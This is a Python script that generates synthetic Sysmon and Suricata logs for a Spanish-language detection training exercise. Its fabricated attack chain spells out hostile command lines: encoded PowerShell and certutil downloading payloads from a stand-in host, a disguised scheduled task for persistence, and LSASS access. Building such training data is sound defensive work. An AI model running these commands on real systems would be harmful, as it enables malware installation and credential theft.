"""Genera terminal/ejercicios/11-deteccion/: eventos de Sysmon y alertas de Suricata para el módulo CP-DET.

sysmon.jsonl: un evento JSON por línea del equipo pc-contab-07 durante una mañana, con actividad normal
y la cadena de un ataque (documento de Office que lanza PowerShell codificado, descarga con certutil,
acceso a LSASS, tarea programada y conexión de mando y control).
eve.json: alertas de Suricata del sensor de red.
Determinista. Uso: python generar_deteccion.py
"""

from __future__ import annotations

import base64
import json
import random
from datetime import datetime, timedelta
from pathlib import Path

rnd = random.Random(22_4688)
DESTINO = Path(__file__).resolve().parent / "terminal" / "ejercicios" / "11-deteccion"
EQUIPO = "pc-contab-07.cn.local"
USUARIO = "CN\\p.ochoa"
eventos: list[dict] = []


def ev(cuando: datetime, eid: int, **campos: object) -> None:
    eventos.append({"UtcTime": cuando.strftime("%Y-%m-%d %H:%M:%S.%f")[:-3], "EventID": eid, "Computer": EQUIPO, **campos})


NORMALES = [
    (r"C:\Program Files\Google\Chrome\Application\chrome.exe", r"C:\Windows\explorer.exe", "chrome.exe"),
    (r"C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE", r"C:\Windows\explorer.exe", "OUTLOOK.EXE"),
    (r"C:\Program Files\Microsoft Office\root\Office16\EXCEL.EXE", r"C:\Windows\explorer.exe", "EXCEL.EXE"),
    (r"C:\Windows\System32\notepad.exe", r"C:\Windows\explorer.exe", "notepad.exe"),
    (r"C:\Program Files\Contable Pro\contable.exe", r"C:\Windows\explorer.exe", "contable.exe"),
    (r"C:\Windows\System32\svchost.exe", r"C:\Windows\System32\services.exe", "svchost.exe -k netsvcs -p"),
    (r"C:\Windows\System32\taskhostw.exe", r"C:\Windows\System32\svchost.exe", "taskhostw.exe"),
]
inicio = datetime(2026, 11, 13, 14, 0, 0)  # 08:00 hora local (UTC-6)
for _ in range(150):
    imagen, padre, linea = rnd.choice(NORMALES)
    t = inicio + timedelta(seconds=rnd.randint(0, 4 * 3600))
    ev(t, 1, Image=imagen, ParentImage=padre, CommandLine=linea, User=USUARIO, IntegrityLevel="Medium")
for _ in range(60):
    t = inicio + timedelta(seconds=rnd.randint(0, 4 * 3600))
    ev(t, 3, Image=r"C:\Program Files\Google\Chrome\Application\chrome.exe", DestinationIp=rnd.choice(["142.250.0.10", "13.107.42.14", "198.51.100.25"]), DestinationPort=443, User=USUARIO)

# Cadena del ataque
t = datetime(2026, 11, 13, 16, 42, 7)
ev(t, 1, Image=r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE", ParentImage=r"C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE",
   CommandLine=r'"WINWORD.EXE" /n "C:\Users\p.ochoa\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\Q3K9\Factura-noviembre.docm"', User=USUARIO, IntegrityLevel="Medium")
orden = r"Invoke-WebRequest -Uri http://203.0.113.66/actualizacion.ps1 -OutFile $env:TEMP\a.ps1"
codificado = base64.b64encode(orden.encode("utf-16-le")).decode()
t += timedelta(seconds=9)
ev(t, 1, Image=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", ParentImage=r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
   CommandLine=f"powershell.exe -NoP -W Hidden -enc {codificado}", User=USUARIO, IntegrityLevel="Medium")
t += timedelta(seconds=14)
ev(t, 1, Image=r"C:\Windows\System32\certutil.exe", ParentImage=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
   CommandLine=r"certutil.exe -urlcache -split -f http://203.0.113.66/svc.bin C:\Users\Public\svchost32.exe", User=USUARIO, IntegrityLevel="Medium")
t += timedelta(seconds=3)
ev(t, 3, Image=r"C:\Windows\System32\certutil.exe", DestinationIp="203.0.113.66", DestinationPort=80, User=USUARIO)
t += timedelta(seconds=40)
ev(t, 1, Image=r"C:\Users\Public\svchost32.exe", ParentImage=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
   CommandLine=r"C:\Users\Public\svchost32.exe", User=USUARIO, IntegrityLevel="Medium")
t += timedelta(seconds=5)
ev(t, 3, Image=r"C:\Users\Public\svchost32.exe", DestinationIp="203.0.113.66", DestinationPort=8443, User=USUARIO)
t += timedelta(minutes=6)
ev(t, 1, Image=r"C:\Windows\System32\schtasks.exe", ParentImage=r"C:\Users\Public\svchost32.exe",
   CommandLine=r'schtasks.exe /create /tn "OneDrive Sync Helper" /tr C:\Users\Public\svchost32.exe /sc onlogon /f', User=USUARIO, IntegrityLevel="Medium")
t += timedelta(minutes=11)
ev(t, 10, SourceImage=r"C:\Users\Public\svchost32.exe", TargetImage=r"C:\Windows\System32\lsass.exe", GrantedAccess="0x1010", User=USUARIO)

eventos.sort(key=lambda e: e["UtcTime"])
DESTINO.mkdir(parents=True, exist_ok=True)
with (DESTINO / "sysmon.jsonl").open("w", encoding="utf-8", newline="\n") as f:
    for e in eventos:
        f.write(json.dumps(e, ensure_ascii=False) + "\n")

# Alertas de Suricata (formato eve.json, una por línea)
alertas = []
base = datetime(2026, 11, 13, 16, 42, 30)
firmas = [
    (2013028, "ET POLICY curl User-Agent Outbound", 3, "10.10.5.40", "198.51.100.25", 80, 1),
    (2027865, "ET INFO Windows certutil.exe User-Agent Observed", 2, "10.10.5.37", "203.0.113.66", 80, 1),
    (2018959, "ET POLICY PE EXE or DLL Windows file download HTTP", 2, "10.10.5.37", "203.0.113.66", 80, 1),
    (9000101, "CN LOCAL Conexión periódica a 203.0.113.66:8443 (posible C2)", 1, "10.10.5.37", "203.0.113.66", 8443, 6),
]
for sid, firma, sev, src, dst, puerto, veces in firmas:
    for i in range(veces):
        alertas.append({
            "timestamp": (base + timedelta(seconds=30 + i * 60 if sid == 9000101 else rnd.randint(0, 20))).strftime("%Y-%m-%dT%H:%M:%S.000000-0600"),
            "event_type": "alert", "src_ip": src, "dest_ip": dst, "dest_port": puerto, "proto": "TCP",
            "alert": {"action": "allowed", "signature_id": sid, "signature": firma, "severity": sev},
        })
alertas.sort(key=lambda a: a["timestamp"])
(DESTINO / "eve.json").write_text("".join(json.dumps(a, ensure_ascii=False) + "\n" for a in alertas), encoding="utf-8", newline="\n")
print(len(eventos), "eventos de Sysmon,", len(alertas), "alertas de Suricata")
